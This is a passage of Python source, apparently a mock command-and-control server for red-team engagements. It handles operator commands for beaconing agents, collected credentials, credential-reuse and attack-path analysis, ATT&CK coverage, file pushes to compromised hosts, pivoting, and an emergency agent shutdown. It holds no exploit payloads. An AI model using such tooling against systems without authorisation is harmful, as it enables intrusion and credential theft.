            # The list carries the address and the last post, never the
            # secret: the word the posts are signed with belongs to the
            # ledger the server keeps.
            with self._lock:
                rows = [dict(h) for h in self.hooks.values()]
                deliveries = list(self.hook_deliveries)
            rows.sort(key=lambda hook: hook["id"])
            for row in rows:
                row.pop("secret", None)
                for delivery in reversed(deliveries):
                    if delivery["hook_id"] == row["id"]:
                        row["last"] = dict(delivery)
                        break
            return ok({"hooks": rows, "count": len(rows)})

        if cmd == "hook.remove":
            hook_id = str(args.get("id", "") or "").strip()
            with self._lock:
                if hook_id not in self.hooks:
                    return fail(f"hook.remove: no such wire {hook_id!r}")
                del self.hooks[hook_id]
            return ok({"id": hook_id, "removed": True})

        if cmd == "hook.test":
            # The operator who wrote a wire down learns now whether the
            # other end is listening, instead of waiting for news.
            hook_id = str(args.get("id", "") or "").strip()
            with self._lock:
                hook = self.hooks.get(hook_id)
                if hook is None:
                    return fail(f"hook.test: no such wire {hook_id!r}")
                hook = dict(hook)
            delivery = self._post_hook(hook, {
                "kind": "hook.test", "at": _now(),
                "data": {"by": operator}, "test": True,
            })
            return ok(delivery)

        # ---- the wall of the techniques the team uses --------------------
        if cmd == "attack.coverage":
            agent_id = str(args.get("agent", "") or "").strip()
            with self._lock:
                tasks = [dict(t) for t in self.tasks.values()]
            done = [t for t in tasks if t.get("state") == "done"
                    and (not agent_id or t.get("agent_id") == agent_id)]
            rows = []
            covered = 0
            for technique_id, name, tactic, kinds in ATTACK_TABLE:
                touched = [t for t in done if t.get("kind") in kinds]
                agents = sorted({str(t.get("agent_id", ""))
                                 for t in touched if t.get("agent_id")})
                row = {"id": technique_id, "name": name, "tactic": tactic,
                       "tasks": len(touched)}
                if agents:
                    row["agents"] = agents
                last = max((float(t.get("completed") or t.get("created") or 0)
                            for t in touched), default=0.0)
                if last:
                    row["last"] = last
                if touched:
                    covered += 1
                rows.append(row)
            mapped = {kind for _, _, _, kinds in ATTACK_TABLE
                      for kind in kinds}
            unmapped = sorted({str(t.get("kind", "")) for t in done
                               if t.get("kind") and t["kind"] not in mapped
                               and t["kind"] not in ATTACK_IGNORED})
            return ok({"techniques": rows, "covered": covered,
                       "total": len(ATTACK_TABLE), "unmapped": unmapped,
                       "agent": agent_id})

        # ---- the digging box of the records ------------------------------
        if cmd == "search.query":
            query = str(args.get("query", "") or "").strip()
            if not query:
                return fail("search.query: the needle was not written")
            if len(query) > 256:
                return fail("search.query: the needle is too long")
            scope = str(args.get("scope", "") or "").strip() or "all"
            if scope not in ("all", "tasks", "notes", "creds"):
                return fail("search.query: the scope is %r" % scope)
            agent_id = str(args.get("agent", "") or "").strip()
            kind = str(args.get("kind", "") or "").strip()
            state = str(args.get("state", "") or "").strip()
            limit = int(args.get("limit") or 25)
            limit = max(1, min(limit, 200))
            fold = _smart_fold(query)
            answer: Dict[str, Any] = {"query": query, "scope": scope}
            count = 0
            if scope in ("all", "tasks"):
                with self._lock:
                    tasks = [dict(t) for t in self.tasks.values()]
                hits = []
                for task in tasks:
                    if agent_id and task.get("agent_id") != agent_id:
                        continue
                    if kind and task.get("kind") != kind:
                        continue
                    if state and task.get("state") != state:
                        continue
                    fields = [("id", str(task.get("id", ""))),
                              ("kind", str(task.get("kind", ""))),
                              ("error", str(task.get("err", "") or "")),
                              ("args", json.dumps(task.get("args") or {})),
                              ("meta", json.dumps(task.get("meta") or {}))]
                    raw = task.get("out") or b""
                    if isinstance(raw, str):
                        raw = raw.encode("utf-8", "replace")
                    if _looks_text(raw):
                        fields.append(("output",
                                       raw.decode("utf-8", "replace")))
                    for name, text in fields:
                        piece = _snippet(text, query, fold)
                        if not piece:
                            continue
                        hits.append({
                            "where": "task", "task_id": task.get("id"),
                            "agent_id": task.get("agent_id"),
                            "kind": task.get("kind"),
                            "state": task.get("state"),
                            "field": name, "snippet": piece,
                            "at": task.get("completed") or task.get("created"),
                        })
                        break
                    if len(hits) >= limit:
                        break
                hits.sort(key=lambda hit: float(hit.get("at") or 0),
                          reverse=True)
                answer["tasks"] = hits
                count += len(hits)
            if scope in ("all", "notes"):
                with self._lock:
                    notes = [dict(n) for n in self.notes.values()]
                hits = []
                for entry in notes:
                    if agent_id and entry.get("agent_id") != agent_id:
                        continue
                    for name, text in (("text", entry.get("text", "")),
                                       ("author", entry.get("author", ""))):
                        piece = _snippet(str(text), query, fold)
                        if not piece:
                            continue
                        hits.append({
                            "where": "note", "note_id": entry.get("id"),
                            "agent_id": entry.get("agent_id"),
                            "field": name, "snippet": piece,
                            "at": entry.get("written"),
                        })
                        break
                    if len(hits) >= limit:
                        break
                hits.sort(key=lambda hit: float(hit.get("at") or 0),
                          reverse=True)
                answer["notes"] = hits
                count += len(hits)
            if scope in ("all", "creds"):
                # The secret of a credential is never part of what is
                # searched or shown.
                with self._lock:
                    creds = [dict(c) for c in self.credentials]
                hits = []
                for row in creds:
                    if agent_id and row.get("agent_id") != agent_id:
                        continue
                    for name in ("account", "target", "source", "kind",
                                 "note"):
                        piece = _snippet(str(row.get(name, "") or ""),
                                         query, fold)
                        if not piece:
                            continue
                        hits.append({
                            "where": "creds", "cred_id": row.get("id"),
                            "agent_id": row.get("agent_id"),
                            "field": name, "snippet": piece,
                            "at": row.get("collected"),
                        })
                        break
                    if len(hits) >= limit:
                        break
                answer["creds"] = hits
                count += len(hits)
            answer["count"] = count
            return ok(answer)

        # ---- the rhythm of the beacons -----------------------------------
        if cmd == "rhythm.get":
            agent_id = str(args.get("agent", "") or "").strip()
            with self._lock:
                beats = list(self.rhythms.get(agent_id) or [])
                record = dict(self.agents.get(agent_id) or {})
            stats = _rhythm_stats(agent_id, beats)
            if stats is None:
                return fail(f"rhythm.get: the host has not called home yet: {agent_id!r}")
            if record:
                stats["sleep"] = int(record.get("sleep", 0) or 0)
                stats["jitter"] = int(record.get("jitter", 0) or 0)
            return ok(stats)

        if cmd == "rhythm.fleet":
            # Clocks first: the host a watcher can set a watch by comes
            # before the host that wanders, because the first kind is
            # the one to fix.
            with self._lock:
                snapshot = {agent: list(beats)
                            for agent, beats in self.rhythms.items()}
            rows = [stats for agent, beats in snapshot.items()
                    if (stats := _rhythm_stats(agent, beats)) is not None]
            order = {"a metronome": 0, "steady": 1, "breathing": 2,
                     "wandering": 3, "young": 4}
            rows.sort(key=lambda row: (order.get(row["shape"], 5),
                                       row.get("cv", 0.0), row["agent_id"]))
            return ok({"fleet": rows, "count": len(rows)})

        # ---- the way in, and who would see it ----------------------------
        if cmd == "exposure.paths":
            sensors = [str(s) for s in (args.get("sensors") or []) if str(s)]
            with self._lock:
                owned = [str(agent) for agent in self.agents]
                creds = [dict(c) for c in self.credentials]
            return ok(_exposure(owned, creds, sensors))

        # ---- the keys as a way in -----------------------------------------
        if cmd == "creds.path":
            goal = _path_host(args.get("goal", ""))
            with self._lock:
                owned = [str(agent) for agent in self.agents]
                creds = [dict(c) for c in self.credentials]
            answer = _killpath(owned, creds, goal)
            answer["owned"] = sorted({_path_host(h) for h in owned})
            if goal:
                if answer["reachable"]:
                    answer["note"] = answer["path"]["note"]
                else:
                    answer["note"] = _no_path_note(goal, len(owned), len(creds))
                    answer["hops"] = []
            else:
                answer["note"] = _path_summary(answer["paths"], len(owned), len(creds))
            return ok(answer)

        # ---- the timeline of the engagement -------------------------------
        if cmd == "dwell.fleet":
            with self._lock:
                hosts = [self._dwell_host(agent) for agent in list(self.dwell)]
            rows = [host for host in hosts if host is not None]
            # longest first: the engagement that lasted is the story
            rows.sort(key=lambda row: (-row["dwell_ms"], row["agent_id"]))
            reached: Dict[str, int] = {}
            deepest, unclassified = "", []
            for row in rows:
                for stage in row.get("stages") or []:
                    reached[stage] = reached.get(stage, 0) + 1
                if row.get("deepest") and _dwell_rank(row["deepest"]) > _dwell_rank(deepest or "access"):
                    deepest = row["deepest"]
                for count in row.get("kinds") or []:
                    if count.get("stage") == "unknown" and count["kind"] not in unclassified:
                        unclassified.append(count["kind"])
            longest = rows[0]["dwell_ms"] if rows and rows[0]["dwell_ms"] >= 0 else -1
            if not rows:
                note = "no host has acted yet: the dwell of this engagement is not measured"
            elif longest < 0:
                note = "no host has acted twice, so no dwell can be measured"
            else:
                note = (f"the longest dwell is {_human_dwell(longest)} on {rows[0]['agent_id']}; "
                        + (f"the fleet reached {deepest}." if deepest else
                           "no host reached a stage the map names"))
            return ok({"hosts": rows, "count": len(rows), "longest_ms": longest,
                       "total_moments": sum(row["moments"] for row in rows),
                       "deepest": deepest, "reached": reached,
                       "unclassified": sorted(unclassified), "note": note})

        if cmd == "dwell.host":
            agent_id = str(args.get("agent", "") or "")
            with self._lock:
                host = self._dwell_host(agent_id)
            if host is None:
                return fail(f"dwell.host: this host has not acted yet: {agent_id!r}")
            return ok(host)

        if cmd == "dwell.coverage":
            sensors = {str(s) for s in (args.get("sensors") or []) if str(s)}
            with self._lock:
                hosts = len([agent for agent in self.dwell if self.dwell.get(agent)])
            rows = []
            for stage in DWELL_ORDER:
                if stage == "unknown":
                    continue
                needed = list(DWELL_SENSORS.get(stage) or [])
                live = [sensor for sensor in needed if sensor in sensors]
                missing = [sensor for sensor in needed if sensor not in sensors]
                if not live:
                    verdict, earliest = "blind", ""
                elif live[0] == needed[0]:
                    verdict, earliest = "seen", needed[0]
                else:
                    verdict, earliest = "late", live[0]
                rows.append({"stage": stage, "needed": needed, "live": live,
                             "missing": missing, "earliest_live": earliest,
                             "verdict": verdict})
            seen = sum(1 for row in rows if row["verdict"] == "seen")
            late = sum(1 for row in rows if row["verdict"] == "late")
            blind = [row["stage"] for row in rows if row["verdict"] == "blind"]
            note = (f"{len(rows)} stage(s): {seen} seen as they happen, "
                    f"{late} seen only afterwards, {len(blind)} blind")
            if blind:
                note += f" ({', '.join(blind)})"
            return ok({"stages": rows, "count": len(rows),
                       "sensors": sorted({s for group in DWELL_SENSORS.values() for s in group}),
                       "hosts": hosts, "note": note + "."})

        # ---- the keys that open more than one door -----------------------
        if cmd == "creds.reuse":
            # The reuse of a password is provable by its digest, without
            # the password ever leaving its vault.
            with self._lock:
                creds = [dict(c) for c in self.credentials]
            groups: Dict[str, Dict[str, Any]] = {}
            for row in creds:
                digest = str(row.get("digest", "") or "")
                if not digest:
                    continue
                group = groups.setdefault(digest, {
                    "digest": digest[:12],
                    "count": 0, "kind": str(row.get("kind", "")),
                    "hosts": set(), "accounts": set(), "targets": set(),
                    "first": 0.0, "last": 0.0,
                })
                group["count"] += 1
                if row.get("agent_id"):
                    group["hosts"].add(str(row["agent_id"]))
                if row.get("account"):
                    group["accounts"].add(str(row["account"]))
                if row.get("target"):
                    group["targets"].add(str(row["target"]))
                if not group["kind"]:
                    group["kind"] = str(row.get("kind", ""))
                when = float(row.get("collected") or 0)
                if when:
                    group["first"] = when if not group["first"] else min(group["first"], when)
                    group["last"] = max(group["last"], when)
            rows = []
            for group in groups.values():
                # One record, or several on one host, is bookkeeping;
                # two hosts is somebody reusing a key.
                if group["count"] < 2 or len(group["hosts"]) < 2:
                    continue
                rows.append({
                    "digest": group["digest"], "count": group["count"],
                    "kind": group["kind"],
                    "hosts": sorted(group["hosts"]),
                    "accounts": sorted(group["accounts"]),
                    "targets": sorted(group["targets"]),
                    "first": group["first"], "last": group["last"],
                })
            rows.sort(key=lambda group: (-group["count"], group["digest"]))
            return ok({"groups": rows, "count": len(rows)})

        # ---- the watches of the silences ---------------------------------
        if cmd == "silence.add":
            agent_id = str(args.get("agent", "") or "").strip()
            if not agent_id:
                return fail("silence.add: the host was not named")
            seconds = int(args.get("seconds") or 0)
            if seconds < 5 or seconds > 7 * 24 * 3600:
                return fail("silence.add: the pause is out of the bounds")
            cooldown = int(args.get("cooldown") or 0) or seconds * 10
            with self._lock:
                for existing in self.silences.values():
                    if existing["agent_id"] == agent_id:
                        return fail("silence.add: the silence of this host "
                                    "is watched already")
                if len(self.silences) >= 512:
                    return fail("silence.add: the team watches too many silences")
                self._silence_seq += 1
                watch_id = f"s-{self._silence_seq:04d}"
                self.silences[watch_id] = {
                    "id": watch_id, "agent_id": agent_id,
                    "seconds": seconds, "cooldown": cooldown,
                    "creator": operator, "created": _now(), "fired": 0.0,
                }
            return ok({"id": watch_id, "agent_id": agent_id,
                       "seconds": seconds, "cooldown": cooldown,
                       "creator": operator, "created": _now()})

        if cmd == "silence.list":
            with self._lock:
                rows = [dict(w) for w in self.silences.values()]
                agents = {aid: dict(a) for aid, a in self.agents.items()}
            rows.sort(key=lambda watch: watch["id"])
            for row in rows:
                record = agents.get(row["agent_id"])
                if record:
                    row["last_seen"] = record.get("last_seen")
                    row["quiet_for"] = int(_now() - float(record.get("last_seen", 0)))
                if row.get("fired"):
                    row["last_fired"] = row["fired"]
                row.pop("fired", None)
            return ok({"watches": rows, "count": len(rows)})

        if cmd == "silence.remove":
            watch_id = str(args.get("id", "") or "").strip()
            with self._lock:
                if watch_id not in self.silences:
                    return fail(f"silence.remove: no such watch {watch_id!r}")
                del self.silences[watch_id]
            return ok({"id": watch_id, "removed": True})

        # ---- the welcome of a new host ------------------------------------
        if cmd == "onboard.add":
            # The first five minutes of a host, written down once.
            name = str(args.get("name", "") or "").strip()
            if not name:
                return fail("onboard.add: the playbook was not named")
            stages: List[Dict[str, Any]] = []
            for row in args.get("stages") or []:
                stage = dict(row or {})
                kind = str(stage.get("kind", "") or "").strip()
                if not kind:
                    return fail("onboard.add: a stage is not a task kind")
                stages.append({"kind": kind,
                               "args": dict(stage.get("args") or {})})
            if not stages:
                return fail("onboard.add: a playbook without stages welcomes nobody")
            if len(stages) > 16:
                return fail("onboard.add: the pack is a deployment, not a welcome")
            with self._lock:
                if len(self.onboards) >= 64:
                    return fail("onboard.add: the shelf of the playbooks is full")
                for pack in self.onboards.values():
                    if pack["name"] == name:
                        return fail("onboard.add: a playbook has this name already")
                self._onboard_seq += 1
                pack_id = f"w-{self._onboard_seq:04d}"
                pack = {
                    "id": pack_id, "name": name, "stages": stages,
                    "tag": str(args.get("tag", "") or "").strip(),
                    "prefix": str(args.get("prefix", "") or "").strip(),
                    "once": bool(args.get("once", True)),
                    "cooldown": int(args.get("cooldown") or 3600),
                    "creator": operator, "created": _now(),
                    "fires": 0, "last_fire": 0.0, "last_agent": "",
                    "failed": 0,
                }
                self.onboards[pack_id] = pack
                out = dict(pack)
            return ok(out)

        if cmd == "onboard.list":
            with self._lock:
                rows = [dict(p) for p in self.onboards.values()]
            rows.sort(key=lambda pack: pack["id"])
            return ok({"playbooks": rows, "count": len(rows)})

        if cmd == "onboard.remove":
            pack_id = str(args.get("id", "") or "").strip()
            with self._lock:
                if pack_id not in self.onboards:
                    return fail(f"onboard.remove: no such playbook {pack_id!r}")
                del self.onboards[pack_id]
                self.onboard_fired.pop(pack_id, None)
            return ok({"id": pack_id, "removed": True})

        if cmd == "onboard.run":
            # The manual welcome: by hand, the filters and the "once"
            # stay home.
            pack_id = str(args.get("id", "") or "").strip()
            agent_id = str(args.get("agent", "") or "").strip()
            with self._lock:
                pack = self.onboards.get(pack_id)
                if pack is None:
                    return fail(f"onboard.run: no such playbook {pack_id!r}")
                if agent_id not in self.agents:
                    return fail(f"onboard.run: no such agent {agent_id!r}")
                stages = [dict(s) for s in pack["stages"]]
            queued = 0
            failed_count = 0
            for stage in stages:
                try:
                    self._queue_task(agent_id, str(stage["kind"]),
                                     dict(stage.get("args") or {}),
                                     by=operator,
                                     source=f"manual:onboard:{pack_id}")
                    queued += 1
                except Exception:
                    failed_count += 1
            with self._lock:
                pack = self.onboards.get(pack_id)
                if pack is not None:
                    pack["fires"] += 1
                    pack["failed"] += failed_count
                    pack["last_fire"] = _now()
                    pack["last_agent"] = agent_id
                self.onboard_fired.setdefault(pack_id, {})[agent_id] = _now()
            self.emit("onboard.fired", agent_id, sender=operator,
                      data={"playbook": pack_id, "queued": queued,
                            "failed": failed_count})
            return ok({"id": pack_id, "agent": agent_id,
                       "queued": queued, "failed": failed_count})

        # ---- the map of the doors ------------------------------------------
        if cmd == "pivot.map":
            return ok(self._pivot_map())

        # ---- the evidence keeps its word -----------------------------------
        if cmd == "artifact.verify":
            name = str(args.get("name", "") or "").strip()
            rows: List[Dict[str, Any]] = []
            checked = broken = 0
            with self._lock:
                entries = [dict(e) for name_e, e in self.artifacts.items()
                           if not name or name_e == name]
            for entry in sorted(entries, key=lambda e: e["name"]):
                data = entry.get("data", b"")
                seen = hashlib.sha256(data).hexdigest()
                ok_row = seen == entry.get("sha256") and len(data) == int(entry.get("size") or -1)
                row = {
                    "name": entry["name"], "sha256": entry.get("sha256", ""),
                    "size": int(entry.get("size") or 0),
                    "created": entry.get("created"), "updated": entry.get("updated"),
                    "checked": _now(), "verified": ok_row,
                }
                if not ok_row:
                    row["found"] = seen
                    row["found_size"] = len(data)
                    broken += 1
                checked += 1
                rows.append(row)
            if name and not checked:
                return fail(f"artifact.verify: no such artifact {name!r}")
            return ok({"artifacts": rows, "checked": checked,
                       "broken": broken, "sealed": False})

        # ---- the sorting hat --------------------------------------------------
        if cmd == "tag.rule.add":
            # One sentence of the hat: when the field of the host
            # contains the needle, the host earns the tag.
            name = str(args.get("name", "") or "").strip()
            field = str(args.get("field", "") or "").strip().lower()
            contains = str(args.get("contains", "") or "").strip()
            prefix = str(args.get("prefix", "") or "").strip()
            tag = str(args.get("tag", "") or "").strip()
            if not name:
                return fail("tag.rule.add: the rule was not named")
            if field not in ("os", "arch", "host", "user", "transport",
                             "version"):
                return fail("tag.rule.add: the field is not one the host "
                            "tells on arrival")
            if not contains and not prefix:
                return fail("tag.rule.add: a rule that looks for nothing "
                            "fires on everything")
            if not tag:
                return fail("tag.rule.add: a rule without a tag colours nobody")
            with self._lock:
                if len(self.tagrules) >= 256:
                    return fail("tag.rule.add: the shelf of the rules is full")
                for rule in self.tagrules.values():
                    if str(rule["name"]).lower() == name.lower():
                        return fail("tag.rule.add: a rule has this name already")
                self._tagrule_seq += 1
                rule_id = f"r-{self._tagrule_seq:04d}"
                rule = {"id": rule_id, "name": name, "field": field,
                        "contains": contains, "prefix": prefix, "tag": tag,
                        "creator": operator, "created": _now(),
                        "fires": 0, "last_fire": 0.0, "last_agent": ""}
                self.tagrules[rule_id] = rule
                out = dict(rule)
            return ok(out)

        if cmd == "tag.rule.list":
            with self._lock:
                rows = [dict(r) for r in self.tagrules.values()]
            rows.sort(key=lambda r: r["id"])
            return ok({"rules": rows, "count": len(rows)})

        if cmd == "tag.rule.remove":
            rule_id = str(args.get("id", "") or "").strip()
            with self._lock:
                if rule_id not in self.tagrules:
                    return fail(f"tag.rule.remove: no such rule {rule_id!r}")
                del self.tagrules[rule_id]
                self.tagrule_fired.pop(rule_id, None)
            return ok({"id": rule_id, "removed": True})

        # ---- the file of a host --------------------------------------------
        if cmd in ("dossier.get", "dossier.list"):
            with self._lock:
                agents = [dict(a) for a in self.agents.values()]
                tasks = [dict(t) for t in self.tasks.values()]
                canaries = [dict(c) for c in self.canaries.values()]
                approvals = [dict(r) for r in self.approvals.values()]
                watched = [dict(b) for b in self.baseline.values()]
            rows = _dossiers(agents, tasks, canaries, approvals, watched)
            if cmd == "dossier.list":
                rows.sort(key=lambda row: (row["score"], row["id"]))
                return ok({"dossiers": rows, "count": len(rows)})
            agent_id = str(args.get("agent", "") or args.get("id", "") or "").strip()
            for row in rows:
                if row["id"] == agent_id:
                    return ok(row)
            return fail(f"dossier.get: no such host {agent_id!r}")

        # ---- the second factor of the operator ---------------------------
        if cmd == "operator.otp.status":
            with self._lock:
                rows = [dict(v) for v in self.otp_secrets.values()]
            rows.sort(key=lambda row: str(row.get("operator", "")))
            for row in rows:
                row.pop("secret", None)
            return ok({"operators": rows, "count": len(rows)})

        if cmd == "operator.otp.rotate":
            # The secret is handed out once, here, and never again.
            target = str(args.get("operator", "") or "").strip() or operator
            if target != operator and self.roles.get(operator, "operator") != "admin":
                return fail("operator.otp.rotate: only an admin may rotate "
                            "the second factor of somebody else")
            issuer = str(args.get("issuer", "") or "").strip()
            secret = base64.b32encode(secrets.token_bytes(20)).decode("ascii").rstrip("=")
            now = _now()
            with self._lock:
                entry = dict(self.otp_secrets.get(target, {}))
                entry.update({
                    "operator": target,
                    "secret": secret,
                    "issuer": issuer,
                    "enabled": True,
                    "rotated": now,
                })
                entry.setdefault("created", now)
                self.otp_secrets[target] = entry
                # A new secret has new steps: the memory of the old ones
                # would refuse the first code of the new phone.
                self.otp_used.pop(target, None)
            uri = ("otpauth://totp/"
                   + quote(f"{issuer}:{target}", safe="")
                   + "?" + urlencode({
                       "secret": secret,
                       "issuer": issuer,
                       "algorithm": "SHA1",
                       "digits": "6",
                       "period": "30",
                   }))
            return ok({
                "operator": target,
                "secret": secret,
                "uri": uri,
                "enabled": True,
                "issuer": issuer,
                "rotated": now,
                "created": entry["created"],
            })

        if cmd == "operator.otp.remove":
            target = str(args.get("operator", "") or "").strip() or operator
            if target != operator and self.roles.get(operator, "operator") != "admin":
                return fail("operator.otp.remove: only an admin may take away "
                            "the second factor of somebody else")
            with self._lock:
                if target not in self.otp_secrets:
                    return fail(f"operator.otp.remove: the operator {target!r} "
                                f"has no second factor")
                del self.otp_secrets[target]
                self.otp_used.pop(target, None)
            return ok({"operator": target, "removed": True})

        if cmd == "sessions.list":
            with self._lock:
                rows = [dict(row) for row in self.open_sessions.values()]
            rows.sort(key=lambda row: row.get("last", 0), reverse=True)
            return ok({"sessions": rows, "count": len(rows)})

        if cmd == "events.list":
            after = int(args.get("after", 0) or 0)
            limit = int(args.get("limit", 100) or 100)
            with self._lock:
                rows = [dict(e) for e in self.events if int(e.get("seq", 0)) > after]
            if limit > 0 and len(rows) > limit:
                rows = rows[-limit:]
            last = int(rows[-1].get("seq", 0)) if rows else after
            return ok({"events": rows, "count": len(rows), "seq": last})

        if cmd == "task.retry":
            task_id = str(args.get("task_id", ""))
            with self._lock:
                task = self.tasks.get(task_id)
                if task is None:
                    return fail("unknown task")
                if task["state"] in ("queued", "delivered"):
                    return fail(f"task {task_id!r} has not finished yet")
                agent_id = task["agent_id"]
                kind = task["kind"]
                task_args = dict(task.get("args") or {})
            new_task = self._queue_task(agent_id, kind, task_args,
                                        by=operator,
                                        source=f"retry:{task_id}")
            return ok({"task_id": new_task["id"], "agent_id": agent_id,
                       "kind": kind, "retried": task_id, "by": operator,
                       "source": new_task.get("source", "")})

        if cmd == "audit.verify":
            # The verification of the ledger: the chain is walked, the
            # first broken link is named, and a head the operator carried
            # from the outside is compared with the end of the walk.
            expect = str(args.get("expect", "") or "").strip()
            with self._lock:
                entries = list(self.audit_entries)
            head = ""
            broken = 0
            reason = ""
            for number, entry in enumerate(entries, 1):
                want = _audit_chain_hash(head, entry)
                if want != entry.get("hash", ""):
                    broken = number
                    reason = "the entry does not follow the one before it"
                    break
                head = str(entry.get("hash", ""))
            answer = {
                "entries": len(entries) if not broken else broken - 1,
                "ok": not broken,
                "broken_at": broken,
                "head": head,
                "reason": reason,
                "files": 1,
                "anchored": False,
                "anchor_ok": False,
            }
            if expect:
                answer["expected"] = expect
                answer["matched"] = expect == head
                if expect != head:
                    answer["ok"] = False
                    answer["reason"] = (
                        "the ledger does not end where the expected head said it did")
            return ok(answer)

        if cmd == "audit.tail":
            # The mock keeps the same append-only JSONL format in memory so the
            # CLI path can be exercised without a Go server.
            limit = int(args.get("limit", 50) or 50)
            with self._lock:
                entries = list(self.audit_entries)[-limit:][::-1]
            return ok({"entries": entries, "enabled": True})

        if cmd == "agents.sleep":
            agent_id = str(args.get("id", ""))
            sleep = int(args.get("sleep", self.sleep))
            jitter = int(args.get("jitter", self.jitter))
            with self._lock:
                if agent_id not in self.agents:
                    return fail("unknown agent")
                self.agents[agent_id]["sleep"] = sleep
                self.agents[agent_id]["jitter"] = jitter
            self.emit("agent.policy", agent_id, data={"sleep": sleep, "jitter": jitter})
            return ok({"id": agent_id, "sleep": sleep, "jitter": jitter})

        if cmd in ("agents.kill", "agents.exit"):
            agent_id = str(args.get("id", ""))
            problem = self._refusal(agent_id, "exit")
            if problem:
                return fail(problem)
            task = self._queue_task(agent_id, "exit", {})
            return ok({"task_id": task["id"], "agent_id": agent_id})

        if cmd == "agents.panic":
            # The end of an engagement on the target side: the beacon is
            # told to exit and the agent refuses every further task.
            #
            # "all" is the deliberate override of the selection rule and it
            # reaches the agents that are asleep as well: the exit command
            # is delivered on their next check-in.
            if bool(args.get("all")):
                with self._lock:
                    targets = [dict(rec) for rec in self.agents.values()]
            else:
                if not _has_targets(args):
                    return fail("agents.panic: no targets")
                targets = _select_agents(self.agents, args)
            if not targets:
                return fail("agents.panic: no agents matched")
            panicked = []
            skipped = []
            for rec in targets:
                agent_id = rec.get("id", "")
                if rec.get("panicked"):
                    skipped.append(agent_id)
                    continue
                problem = self._refusal(agent_id, "exit")
                if problem:
                    skipped.append(agent_id)
                    continue
                # The exit command goes first: a burned agent refuses every
                # task, including the one that shuts it down.
                self._queue_task(agent_id, "exit", {})
                with self._lock:
                    record = self.agents.get(agent_id)
                    if record is not None:
                        record["panicked"] = True
                panicked.append(agent_id)
            self.emit("agent.panic", data={"agents": panicked})
            return ok({"panicked": panicked, "count": len(panicked),
                       "skipped": skipped})

        # ---- the server-side file store ----------------------------------
        if cmd == "artifact.list":
            with self._lock:
                rows = [
                    {
                        "name": rec["name"],
                        "sha256": rec["sha256"],
                        "size": rec["size"],
                        "created": rec["created"],
                        "updated": rec["updated"],
                    }
                    for rec in sorted(self.artifacts.values(),
                                      key=lambda r: r["name"])
                ]
            return ok({"artifacts": rows, "count": len(rows),
                       "policy": dict(self.artifact_policy)})

        if cmd == "artifact.policy":
            with self._lock:
                if "max_age_days" in args or "max_total_bytes" in args:
                    self.artifact_policy = {
                        "max_age_days": max(0, int(args.get("max_age_days", 0) or 0)),
                        "max_total_bytes": max(0, int(args.get("max_total_bytes", 0) or 0)),
                    }
                    expired = self._artifact_sweep_locked()
                else:
                    expired = []
                policy = dict(self.artifact_policy)
            if expired:
                self.emit("artifact.expired", data={"names": expired})
            return ok({"policy": policy, "expired": expired})

        if cmd == "artifact.put":
            # The upload is chunked: the frames are bounded, so a file
            # arrives as a series of appends at increasing offsets.  The last
            # chunk carries "eof" and is the one that writes the blob.
            name = str(args.get("name", ""))
            if not name:
                return fail("artifact.put needs a name")
            data = args.get("data") or b""
            if isinstance(data, str):
                data = data.encode()
            data = bytes(data)
            offset = int(args.get("offset", 0) or 0)
            eof = bool(args.get("eof", False))
            with self._lock:
                if offset == 0:
                    # The first chunk starts a fresh upload and replaces
                    # whatever was stored under the name before.
                    self.artifact_uploads[name] = bytearray()
                buf = self.artifact_uploads.get(name)
                if buf is None:
                    return fail("artifact.put: the upload does not start at offset 0")
                if offset != len(buf):
                    return fail("artifact.put: the chunk is out of order")
                buf.extend(data)
                received = len(buf)
                if not eof:
                    return ok({"name": name, "received": received, "eof": False})
                blob = bytes(buf)
                self.artifact_uploads.pop(name, None)
                digest = hashlib.sha256(blob).hexdigest()
                now = _now()
                old = self.artifacts.get(name)
                self.artifacts[name] = {
                    "name": name,
                    "sha256": digest,
                    "size": len(blob),
                    "created": old["created"] if old else now,
                    "updated": now,
                    "data": blob,
                }
                expired = self._artifact_sweep_locked()
            reply = {"name": name, "sha256": digest, "size": len(blob), "eof": True}
            if expired:
                reply["expired"] = expired
                self.emit("artifact.expired", data={"names": expired})
            return ok(reply)

        if cmd == "artifact.get":
            name = str(args.get("name", ""))
            offset = int(args.get("offset", 0) or 0)
            limit = int(args.get("limit", 0) or 0)
            with self._lock:
                rec = self.artifacts.get(name)
                if rec is None:
                    return fail("artifact.get: no such artifact")
                blob = rec["data"]
                size = len(blob)
                start = max(0, min(offset, size))
                end = size if limit <= 0 else min(size, start + limit)
                chunk = blob[start:end]
                row = {
                    "name": name,
                    "sha256": rec["sha256"],
                    "size": size,
                    "offset": start,
                    "eof": end >= size,
                    "data": chunk,
                }
            return ok(row)

        if cmd == "artifact.remove":
            name = str(args.get("name", ""))
            with self._lock:
                if name not in self.artifacts:
                    return fail("artifact.remove: no such artifact")
                del self.artifacts[name]
                self.artifact_uploads.pop(name, None)
            return ok({"name": name, "removed": True})

        if cmd == "artifact.push":
            # The file travels to the agent as a chain of upload tasks, one
            # per chunk: the beacon writes them one after the other and only
            # the last one closes the file and reports its digest.
            name = str(args.get("name", ""))
            agent_id = str(args.get("agent", "") or args.get("id", "") or "")
            if not name:
                return fail("artifact.push needs a name")
            if not agent_id:
                return fail("artifact.push needs an agent")
            with self._lock:
                rec = self.artifacts.get(name)
                if rec is None:
                    return fail("artifact.push: no such artifact")
                blob = rec["data"]
                digest = rec["sha256"]
                size = rec["size"]
            problem = self._refusal(agent_id, "upload")
            if problem:
                return fail(problem)
            path = str(args.get("path", "") or "") or f"/tmp/{name}"
            stages = []
            for off in range(0, max(len(blob), 1), ARTIFACT_CHUNK):
                end = min(off + ARTIFACT_CHUNK, len(blob))
                stages.append({
                    "kind": "upload",
                    "args": {
                        "path": path,
                        "offset": off,
                        "data": blob[off:end],
                        "eof": end >= len(blob),
                    },
                })
            chain_id = new_id("chain")
            with self._lock:
                if agent_id not in self.agents:
                    return fail(f"unknown agent {agent_id!r}")
                self.chains[chain_id] = {
                    "id": chain_id,
                    "agent_id": agent_id,
                    "stages": stages,
                    "stage": 0,
                }
            task = self._queue_task(agent_id, "upload", stages[0]["args"])
            with self._lock:
                task["chain_id"] = chain_id
                task["stage"] = 0
            self.emit("chain.started", agent_id, task_id=task["id"],
                      data={"chain": chain_id, "stages": len(stages)})
            return ok({"chain_id": chain_id, "task_id": task["id"],
                       "agent_id": agent_id, "stages": len(stages),
                       "size": size, "sha256": digest, "path": path})

        # ---- pivoting ---------------------------------------------------
        if cmd == "pivot.list":
            with self._lock:
                tunnels = [dict(t) for t in self.pivots.values()]
                sessions = len(self.tunnel_sessions)
